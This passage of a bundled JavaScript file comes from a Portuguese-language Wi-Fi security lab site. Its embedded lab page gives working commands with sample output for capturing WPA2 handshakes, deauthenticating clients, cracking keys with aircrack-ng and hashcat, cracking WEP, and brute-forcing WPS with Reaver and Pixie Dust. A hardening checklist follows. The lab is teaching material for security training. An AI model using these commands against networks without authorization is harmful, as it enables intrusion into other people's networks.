 AA:BB:CC:44:55:66  36  -55  WPA3   LabRouter</span>
<span class="cw"> AA:BB:CC:77:88:99   1  -78  WEP    OldRouter     ← crack em minutos</span></code></pre>

    <h3><span class="num-item">3</span>Capturar handshake WPA2</h3>
    <pre><code><span class="cm"># Focar em canal e BSSID do alvo</span>
airodump-ng -c 6 --bssid AA:BB:CC:11:22:33 -w handshake wlan0mon

<span class="cm"># Em outro terminal: desautenticar cliente para forçar reconexão</span>
aireplay-ng -0 5 -a AA:BB:CC:11:22:33 -c DD:EE:FF:00:11:22 wlan0mon

<span class="cw">Enviando 5 frames de DeAuth direcionados...</span>
<span class="cs">WPA handshake: AA:BB:CC:11:22:33  ← capturado com sucesso</span></code></pre>

    <h3><span class="num-item">4</span>Tentativa de recuperação da chave por dicionário</h3>
    <pre><code><span class="cm"># Testar senhas do wordlist rockyou contra o handshake capturado</span>
aircrack-ng -w /usr/share/wordlists/rockyou.txt handshake-01.cap

<span class="cm">Testando 14.341.564 chaves...</span>
<span class="cs">KEY FOUND! [ senha123 ]
Tempo decorrido: 4m 23s  |  Velocidade: 54.521 chaves/s</span></code></pre>

    <h3>WEP - crack direto (protocolo obsoleto)</h3>
    <pre><code><span class="cm"># Coletar IVs via ataque de reinjeção ARP</span>
aireplay-ng -3 -b AA:BB:CC:77:88:99 wlan0mon

<span class="cm"># Iniciar crack quando houver IVs suficientes (~50.000)</span>
aircrack-ng -b AA:BB:CC:77:88:99 captura-01.cap

<span class="cs">KEY FOUND! [ 1A:2B:3C:4D:5E ]</span>
<span class="cm"># WEP é quebrado em minutos - nunca utilize este protocolo</span></code></pre>

    <h3>Restaurar interface ao modo gerenciado</h3>
    <pre><code>airmon-ng stop wlan0mon && service NetworkManager restart</code></pre>
</section>

<section id="reaver">
<h2>4. Reaver - ataque ao WPS PIN</h2>
<p>
      O WPS (Wi-Fi Protected Setup) possui uma vulnerabilidade de design documentada: o PIN de
      8 dígitos é verificado em duas metades independentes, reduzindo o espaço de busca de
      100 milhões de combinações para apenas <strong>cerca de 11.000 tentativas</strong>.
      Roteadores com WPS ativo são, portanto, suscetíveis a ataques de força bruta.
    </p>

    <h3><span class="num-item">1</span>Verificar roteadores com WPS ativo</h3>
    <pre><code><span class="cm"># Listar APs com WPS e status de bloqueio</span>
wash -i wlan0mon --ignore-fcs

<span class="cm"> BSSID              Ch  dBm  WPS  Lck  ESSID</span>
<span class="cs"> AA:BB:CC:11:22:33   6  -62  2.0  No   TargetRouter   ← WPS ativo e desbloqueado</span>
<span class="cw"> AA:BB:CC:44:55:66  36  -55  2.0  Yes  LabRouter      ← WPS bloqueado após tentativas</span></code></pre>

    <h3><span class="num-item">2</span>Brute-force do PIN WPS</h3>
    <pre><code><span class="cm"># -vv = verbose | --delay = pausa entre tentativas para evitar lockout</span>
reaver -i wlan0mon -b AA:BB:CC:11:22:33 -vv --delay 1 --no-associate

<span class="cs">[+] Tentando PIN 12345670
[+] Tentando PIN 00005678</span>
<span class="cw">[!] Rate limiting detectado - aumentando delay para 5s...</span>
<span class="cs">[+] WPS PIN: '87654321'
[+] WPA PSK: 'MinhaRedeFibra2024'</span></code></pre>

    <h3><span class="num-item">3</span>Pixie Dust attack (ataque offline, muito mais rápido)</h3>
    <p>
      O ataque Pixie Dust explora a geração fraca de nonces aleatórios em chips vulneráveis
      (Ralink, Broadcom, Realtek antigos). Em vez de testar PINs sequencialmente, a chave é
      derivada offline a partir de dois nonces capturados em uma única troca de mensagens WPS.
    </p>
    <pre><code><span class="cm"># -K 1 = habilitar Pixie Dust attack</span>
reaver -i wlan0mon -b AA:BB:CC:11:22:33 -vv -K 1

<span class="cs">[Pixie-Dust] Nonces capturados. Calculando chave offline...
[Pixie-Dust] WPS PIN recuperado em 43 segundos!</span></code></pre>

    <h3>Comparativo dos métodos</h3>
    <div class="table-wrap">
      <table>
        <tr><th>Método</th><th>Tempo estimado</th><th>Requisito</th></tr>
        <tr><td>Brute-force PIN</td><td>2-10 horas</td><td>WPS ativo, sem lockout</td></tr>
        <tr><td>Pixie Dust</td><td>Segundos a minutos</td><td>Chip vulnerável (Ralink, Broadcom antigo)</td></tr>
      </table>
    </div>

    <div class="aviso" style="margin-top:1rem">
      Roteadores modernos implementam <strong>lockout automático</strong> após 3 a 5 tentativas falhas consecutivas,
      tornando o brute-force inviável na prática. A contramedida mais eficaz é desabilitar o WPS completamente.
    </div>
</section>

<section id="wifite">
<h2>5. Wifite - automação completa</h2>
<p>
      Wifite orquestra automaticamente as ferramentas da suite Aircrack-ng e o Reaver,
      selecionando o vetor de ataque mais adequado para cada rede identificada.
      Reduz a necessidade de executar comandos individuais em sequência durante uma auditoria.
    </p>

    <h3>Uso básico</h3>
    <pre><code><span class="cm"># Escanear, selecionar alvos e atacar automaticamente</span>
wifite --wpa --wps --dict /usr/share/wordlists/rockyou.txt

<span class="cs"> [+] Escaneando alvos... (CTRL+C para parar e listar)</span>

<span class="cm">   NUM  ESSID           BSSID              CH  ENC   WPS  CLIENTES</span>
<span class="cs">     1  TargetNet       AA:BB:CC:11:22:33   6  WPA2  Sim  3
     2  OldRouter       AA:BB:CC:77:88:99   1  WEP   Não  1</span>

<span class="cw"> [!] Atacando #1 TargetNet (WPA2 + WPS)</span>
<span class="cs"> [+] Pixie-Dust concluído em 1m 12s
 [+] Resultado → PSK: senha123</span></code></pre>

    <h3>Opções de filtragem</h3>
    <pre><code><span class="cm"># Apenas redes com sinal forte, sem enviar frames de desautenticação</span>
wifite --wpa --min-power -60 --nodeauth

<span class="cm"># Somente ataque WPS, ignorar handshake WPA</span>
wifite --wps --no-wpa

<span class="cm"># Capturar PMKID (não exige cliente associado)</span>
wifite --pmkid</code></pre>

    <h3>Pós-captura com Hashcat (aceleração por GPU)</h3>
    <p>
      Para aumentar significativamente a velocidade de recuperação de senhas, é possível converter
      a captura para o formato nativo do Hashcat e utilizar a GPU da máquina de testes.
    </p>
    <pre><code><span class="cm"># Converter handshake .cap para formato Hashcat (hc22000)</span>
hcxpcapngtool -o hash.hc22000 handshake.pcap

<span class="cm"># Executar crack com regras de mutação de senha</span>
hashcat -m 22000 hash.hc22000 rockyou.txt --rules-file best64.rule

<span class="cs">Session: hashcat  STATUS: Cracked
Hash: $PMKID$...:MinhaRede:senhaForte99
Velocidade: 2.1 MH/s  (RTX 3080)</span></code></pre>

    <h3>Comparativo de velocidade</h3>
    <div class="table-wrap">
      <table>
        <tr><th>Método</th><th>Velocidade aproximada</th><th>Observação</th></tr>
        <tr><td>aircrack-ng (CPU)</td><td>50-200 mil chaves/s</td><td>Depende do processador</td></tr>
        <tr><td>hashcat (GPU mid-range)</td><td>500 mil - 2 M chaves/s</td><td>RTX 3060 ou superior</td></tr>
        <tr><td>hashcat (GPU high-end)</td><td>2-5 M chaves/s</td><td>RTX 3080/4080</td></tr>
      </table>
    </div>

    <div class="badge-row" style="margin-top:1rem">
      <span class="badge badge-blue">orquestra aircrack-ng + reaver</span>
      <span class="badge badge-green">ideal para auditorias completas</span>
      <span class="badge badge-orange">requer root e monitor mode</span>
    </div>
</section>

<section id="defesa">
<h2>6. Hardening e defesa</h2>
<p>
      O conhecimento das técnicas de ataque é essencial para implementar contramedidas eficazes.
      A seguir, um checklist de configurações que eliminam ou mitigam os vetores abordados neste laboratório.
    </p>

    <h3>Checklist de segurança para roteadores</h3>
    <ul class="check">
      <li><span class="ok">✓</span><span>Usar <strong>WPA3</strong> sempre que possível. Mínimo aceitável: WPA2-AES (CCMP). Nunca usar TKIP ou WEP.</span></li>
      <li><span class="ok">✓</span><span><strong>Desabilitar WPS</strong> completamente no painel de administração do roteador.</span></li>
      <li><span class="ok">✓</span><span>Senha Wi-Fi com <strong>16 ou mais caracteres</strong>, gerada aleatoriamente, com letras, números e símbolos.</span></li>
      <li><span class="ok">✓</span><span>Habilitar <strong>PMF</strong> (Protected Management Frames / IEEE 802.11w) para proteção contra ataques de desautenticação.</span></li>
      <li><span class="ok">✓</span><span>Criar <strong>rede isolada para dispositivos IoT</strong> via VLAN ou rede de convidados sem acesso à rede principal.</span></li>
      <li><span class="ok">✓</span><span><strong>Atualizar o firmware</strong> do roteador regularmente para corrigir vulnerabilidades conhecidas.</span></li>
      <li><span class="ok">✓</span><span>Monitorar a própria rede com Kismet configurado como <strong>IDS</strong> para detectar ataques e rogue APs.</span></li>
      <li><span class="nao">✗</span><span>Evitar senhas baseadas em nome da rede, endereço residencial, data ou nome de pessoa.</span></li>
      <li><span class="nao">✗</span><span>Evitar acumular redes salvas no dispositivo - probe requests revelam histórico de conexões.</span></li>
      <li><span class="nao">✗</span><span>Não manter redes abertas sem autenticação em ambientes com dados sensíveis.</span></li>
    </ul>

    <h3>Gerar senha forte via linha de comando</h3>
    <pre><code><span class="cm"># Gerar 24 bytes aleatórios em base64</span>
openssl rand -base64 24
<span class="cs">K9mXpQ2vRw7nLsYdFhJcUbE4==   ← use como senha Wi-Fi</span>

<span class="cm"># Alternativa: caracteres alfanuméricos e símbolos</span>
tr -dc 'A-Za-z0-9!@#$%' &lt; /dev/urandom | head -c 20; echo
<span class="cs">mK8!xR2@qP5#wL9$vN3%</span></code></pre>

    <h3>Verificar se a senha foi exposta em vazamentos</h3>
    <pre><code><span class="cm"># Calcular SHA-1 da senha localmente</span>
echo -n "SuaSenha123" | sha1sum | cut -c1-5
<span class="cs">A94A8   ← consulte os 5 primeiros caracteres em haveibeenpwned.com/passwords</span>
<span class="cm"># O método k-anonymity garante que a senha completa nunca sai do seu sistema</span></code></pre>

    <h3>Comparativo de protocolos de segurança Wi-Fi</h3>
    <div class="table-wrap">
      <table>
        <tr><th>Protocolo</th><th>Ano</th><th>Criptografia</th><th>Situação</th></tr>
        <tr><td>WEP</td><td>1997</td><td>RC4 (quebrado)</td><td><strong style="color:var(--vermelho)">Obsoleto - nunca use</strong></td></tr>
        <tr><td>WPA</td><td>2003</td><td>TKIP (fraco)</td><td><strong style="color:var(--vermelho)">Obsoleto - nunca use</strong></td></tr>
        <tr><td>WPA2-TKIP</td><td>2004</td><td>TKIP (fraco)</td><td><strong style="color:var(--vermelho)">Evitar</strong></td></tr>
        <tr><td>WPA2-AES</td><td>2004</td><td>AES-CCMP 128 bits</td><td><strong style="color:var(--muted)">Aceitável</strong></td></tr>
        <tr><td>WPA3-Personal</td><td>2018</td><td>AES-CCMP 128 bits + SAE</td><td><strong style="color:var(--muted)">Recomendado</strong></td></tr>
        <tr><td>WPA3-Enterprise</td><td>2018</td><td>AES-GCMP 256 bits</td><td><strong style="color:var(--teal)">Máxima segurança</strong></td></tr>
      </table>
    </div>

    <h3>Referências e próximos passos</h3>
    <div class="link-grid">
      <div class="link-card">
        <div class="lc-label">Certificação</div>
        <div class="lc-title">CEH - EC-Council</div>
        <div class="lc-desc">Certified Ethical Hacker. Cobre extensivamente pentest Wi-Fi.</div>
        <a class="lc-link" href="https://www.eccouncil.org/train-certify/certified-ethical-hacker-ceh/" target="_blank">ec-council.org ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Certificação</div>
        <div class="lc-title">eJPT - eLearnSecurity</div>
        <div class="lc-desc">Entry-level. Inclui módulo de segurança wireless.</div>
        <a class="lc-link" href="https://ine.com/security/certifications/ejpt-certification" target="_blank">ine.com ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Prática</div>
        <div class="lc-title">TryHackMe</div>
        <div class="lc-desc">Sala "WiFi Hacking" com ambiente controlado e guiado.</div>
        <a class="lc-link" href="https://tryhackme.com" target="_blank">tryhackme.com ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Documentação</div>
        <div class="lc-title">Aircrack-ng Wiki</div>
        <div class="lc-desc">Referência oficial da suite com tutoriais e compatibilidade.</div>
        <a class="lc-link" href="https://www.aircrack-ng.org/documentation.html" target="_blank">aircrack-ng.org ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Distribuição</div>
        <div class="lc-title">Kali Linux</div>
        <div class="lc-desc">Distribuição Debian voltada a testes de segurança, pesquisa, forense e auditorias autorizadas.</div>
        <a class="lc-link" href="https://www.kali.org/" target="_blank" rel="noreferrer">kali.org ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Distribuição</div>
        <div class="lc-title">Parrot OS Security</div>
        <div class="lc-desc">Plataforma de segurança para pentest, forense digital, engenharia reversa e pesquisa.</div>
        <a class="lc-link" href="https://parrotsec.org/" target="_blank" rel="noreferrer">parrotsec.org ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Access point</div>
        <div class="lc-title">Mercusys MR30G AC1200</div>
        <div class="lc-desc">Roteador dual-band AC1200 com portas Gigabit, MU-MIMO e modo Access Point, adequado para laboratório isolado.</div>
        <a class="lc-link" href="https://www.mercusys.com.br/product/wifi-router/mr30g/v1.2/" target="_blank" rel="noreferrer">mercusys.com.br ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Access point</div>
        <div class="lc-title">TP-Link Archer C6</div>
        <div class="lc-desc">Roteador dual-band 802.11ac/AC1200-AC1300, com suporte a 2.4 GHz e 5 GHz, útil para cenários de laboratório.</div>
        <a class="lc-link" href="https://www.tp-link.com/br/home-networking/wifi-router/archer-c6/" target="_blank" rel="noreferrer">tp-link.com ↗</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Lab Anterior</div>
        <div class="lc-title">Lab 04 - Ataques e Contramedidas</div>
        <div class="lc-desc">DeAuth, Evil Twin, WPS e contramedidas práticas no ambiente isolado.</div>
        <a class="lc-link" href="lab04-ataques.html">← Voltar</a>
      </div>
      <div class="link-card">
        <div class="lc-label">Índice</div>
        <div class="lc-title">Todos os laboratórios</div>
        <div class="lc-desc">Retornar à página inicial com todos os 5 laboratórios da série.</div>
        <a class="lc-link" href="index.html">← Índice</a>
      </div>
    </div>
</section>
`},u={"&amp;":`&`,"&lt;":`<`,"&gt;":`>`,"&quot;":`"`,"&#39;":`'`},d=e=>e.replace(/<[^>]+>/g,``).replace(/&(amp|lt|gt|quot|#39);/g,e=>u[e]).trim();function f(e){let t=l[e],n=[],r=/<section id="([^"]+)">\s*<h2>([\s\S]*?)<\/h2>([\s\S]*?)<\/section>/g,i;for(;i=r.exec(t);)n.push({id:i[1],titulo:i[2],rotulo:d(i[2]).replace(/^\d+\.\s*/,``),html:i[3].trim()});return n}var p=n(),m=`https://github.com/peotta/lab-wifi`;function h({lab:e}){let t=c[e],n=f(e),a=[{id:`topo`,label:`Roteiro`,secoes:[{id:`aviso`,label:`Aviso legal`},...n.map(e=>({id:e.id,label:e.rotulo}))]}];(0,o.useEffect)(()=>{window.ptTerminal?.()},[]);let s=(0,p.jsx)(`section`,{className:`hero guide-hero`,id:`topo`,"aria-labelledby":`lab-title`,children:(0,p.jsxs)(`div`,{className:`container hero-grid`,children:[(0,p.jsxs)(`div`,{className:`hero-copy`,children:[(0,p.jsx)(`p`,{className:`eyebrow`,children:t.eyebrow}),(0,p.jsx)(`h1`,{id:`lab-title`,children:t.titulo}),(0,p.jsx)(`p`,{className:`hero-text`,dangerouslySetInnerHTML:{__html:t.lead}}),(0,p.jsx)(`ul`,{className:`tag-cloud tag-cloud-sm lab-badges`,"aria-label":`Características do laboratório`,children:t.badges.map(e=>(0,p.jsx)(`li`,{children:e},e))}),(0,p.jsxs)(`div`,{className:`hero-actions`,children:[(0,p.jsxs)(`a`,{className:`button button-primary`,href:`/labs/index.html`,children:[(0,p.jsx)(`span`,{"aria-hidden":`true`,children:`←`}),` Todos os laboratórios`]}),(0,p.jsxs)(`a`,{className:`button button-ghost`,href:m,target:`_blank`,rel:`noreferrer`,children:[`Material no GitHub `,(0,p.jsx)(`span`,{"aria-hidden":`true`,children:`↗`})]})]})]}),(0,p.jsx)(`dl`,{className:`card hero-summary`,children:t.stats.map(e=>(0,p.jsxs)(`div`,{children:[(0,p.jsx)(`dt`,{children:e.rotulo}),(0,p.jsx)(`dd`,{children:e.valor})]},e.rotulo))})]})});return(0,p.jsxs)(i,{toc:a,brandSub:`laboratórios / segurança Wi-Fi`,menuLabel:`Seções do roteiro`,hero:s,children:[(0,p.jsx)(r,{id:`aviso`,title:`Aviso legal`,children:(0,p.jsx)(`p`,{className:`callout`,dangerouslySetInnerHTML:{__html:t.aviso}})}),n.map(e=>(0,p.jsx)(r,{id:e.id,title:(0,p.jsx)(`span`,{dangerouslySetInnerHTML:{__html:e.titulo}}),children:(0,p.jsx)(`div`,{className:`lab-conteudo`,dangerouslySetInnerHTML:{__html:e.html}})},e.id))]})}var g=[{id:`lab01`,num:`Laboratório 01`,titulo:`Reconhecimento Passivo com Kismet`,texto:`Mapeamento de redes IEEE 802.11 sem emitir quadros, detecção de access points e clientes ocultos, e configuração de IDS sem fio.`,topicos:[`Kismet`,`802.11`,`WIDS`,`RF Recon`],href:`/labs/lab01-reconhecimento.html`},{id:`lab02`,num:`Laboratório 02`,titulo:`Captura & Análise com Wireshark`,texto:`Inspeção profunda de frames de gerenciamento, controle e dados 802.11, beacon frames e decodificação do handshake EAPOL de 4 vias.`,topicos:[`Wireshark`,`EAPOL`,`Beacon Frames`,`PCAP`],href:`/labs/lab02-captura.html`},{id:`lab03`,num:`Laboratório 03`,titulo:`Protocolos & Handshakes WPA2 / WPA3`,texto:`Estudo comparativo entre a segurança do WPA2-PSK (troca EAPOL e vulnerabilidade a dicionário) e o WPA3 SAE (Dragonfly / ECC).`,topicos:[`WPA2`,`WPA3-SAE`,`Dragonfly`,`Criptografia`],href:`/labs/lab03-protocolos.html`},{id:`lab04`,num:`Laboratório 04`,titulo:`Simulação de Ataques & Defesa`,texto:`Análise de ataques de desautenticação (Deauth), Evil Twin, Rogue AP e implementação de contra-medidas defensivas com 802.11w (PMF).`,topicos:[`Deauth Attack`,`Rogue AP`,`802.11w PMF`,`Hardening`],href:`/labs/lab04-ataques.html`},{id:`lab05`,num:`Laboratório 05`,titulo:`Arsenal de Ferramentas & Pentest`,texto:`Domínio das ferramentas de auditoria e pentest wireless: Aircrack-ng, Airodump-ng, Aireplay-ng, Reaver, Hashcat e fluxos profissionais.`,topicos:[`Aircrack-ng`,`Kali Linux`,`Hashcat`,`Pentest`],href:`/labs/lab05-ferramentas.html`}],_=[{id:`wireshark-unb`,num:`Repositório & Roteiros • UnB`,titulo:`Análise de Tráfego com Wireshark`,texto:`Laboratórios práticos de captura e dissecação de protocolos TCP/IP, DNS, HTTP/HTTPS, Telnet/SSH e análise de tráfego de rede desenvolvidos na Universidade de Brasília.`,topicos:[`Wireshark`,`TCP/IP`,`DNS`,`Forense de Rede`],href:`https://github.com/peotta/lab-wireshark-unb/tree/main`},{id:`kali-docker`,num:`Ambiente em Contêiner`,titulo:`Kali Linux em Contêiner Docker`,texto:`Ambiente de experimentação prático, leve e isolado para testes de invasão e auditoria de segurança baseado em Docker e Kali Linux para estudantes e pesquisadores.`,topicos:[`Kali Linux`,`Docker`,`Contêineres`,`Pentest`],href:`https://github.com/peotta/lab-kali-docker`}],v=[{id:`topo`,label:`Laboratórios`,secoes:[{id:`roteiros`,label:`Roteiros de segurança Wi-Fi`},{id:`repositorios`,label:`Repositórios e ambientes`}]}];function y(){return(0,p.jsx)(`section`,{className:`hero guide-hero`,id:`topo`,"aria-labelledby":`labs-title`,children:(0,p.jsxs)(`div`,{className:`container hero-grid`,children:[(0,p.jsxs)(`div`,{className:`hero-copy`,children:[(0,p.jsx)(`p`,{className:`eyebrow`,children:`Ambiente Prático de Ensino & Pesquisa`}),(0,p.jsx)(`h1`,{id:`labs-title`,children:`Laboratórios Práticos de Redes & Segurança`}),(0,p.jsx)(`p`,{className:`hero-text`,children:`Roteiros estruturados para experimentação controlada em cibersegurança, análise de tráfego, protocolos IEEE 802.11, ataques de autenticação e mitigação defensiva.`}),(0,p.jsxs)(`div`,{className:`hero-actions`,children:[(0,p.jsx)(`a`,{className:`button button-primary`,href:`#roteiros`,children:`Ver roteiros`}),(0,p.jsx)(`a`,{className:`button button-ghost`,href:`/guias/wifi.html`,children:`Guia Wi-Fi`}),(0,p.jsx)(`a`,{className:`button button-ghost`,href:`/Simul-Net/`,children:`Simul-Net`}),(0,p.jsx)(`a`,{className:`button button-ghost`,href:`/certificacoes/ccna.html`,children:`CCNA`})]})]}),(0,p.jsxs)(`dl`,{className:`card hero-summary`,children:[(0,p.jsxs)(`div`,{children:[(0,p.jsx)(`dt`,{children:`Roteiros de segurança Wi-Fi`}),(0,p.jsx)(`dd`,{children:`5 laboratórios, do reconhecimento à defesa`})]}),(0,p.jsxs)(`div`,{children:[(0,p.jsx)(`dt`,{children:`Repositórios e ambientes`}),(0,p.jsx)(`dd`,{children:`Wireshark (UnB) e Kali Linux em Docker`})]})]})]})})}function b(){return(0,p.jsxs)(i,{toc:v,brandSub:`laboratórios práticos`,menuLabel:`Seções da página`,hero:(0,p.jsx)(y,{}),children:[(0,p.jsx)(r,{id:`roteiros`,title:`Roteiros de segurança Wi-Fi`,children:(0,p.jsx)(`div`,{className:`g2`,children:g.map(e=>(0,p.jsx)(a,{...e,acao:`Iniciar ${e.num}`},e.id))})}),(0,p.jsx)(r,{id:`repositorios`,title:`Repositórios e ambientes`,children:(0,p.jsx)(`div`,{className:`g2`,children:_.map(e=>(0,p.jsx)(a,{...e,acao:`Acessar no GitHub`,externo:!0},e.id))})})]})}function x(e){return e===`indice`?(0,p.jsx)(b,{}):(0,p.jsx)(h,{lab:e})}var S=document.getElementById(`root`),C=(0,p.jsx)(o.StrictMode,{children:x(S.dataset.pagina)});S.hasChildNodes()?(0,s.hydrateRoot)(S,C):(0,s.createRoot)(S).render(C);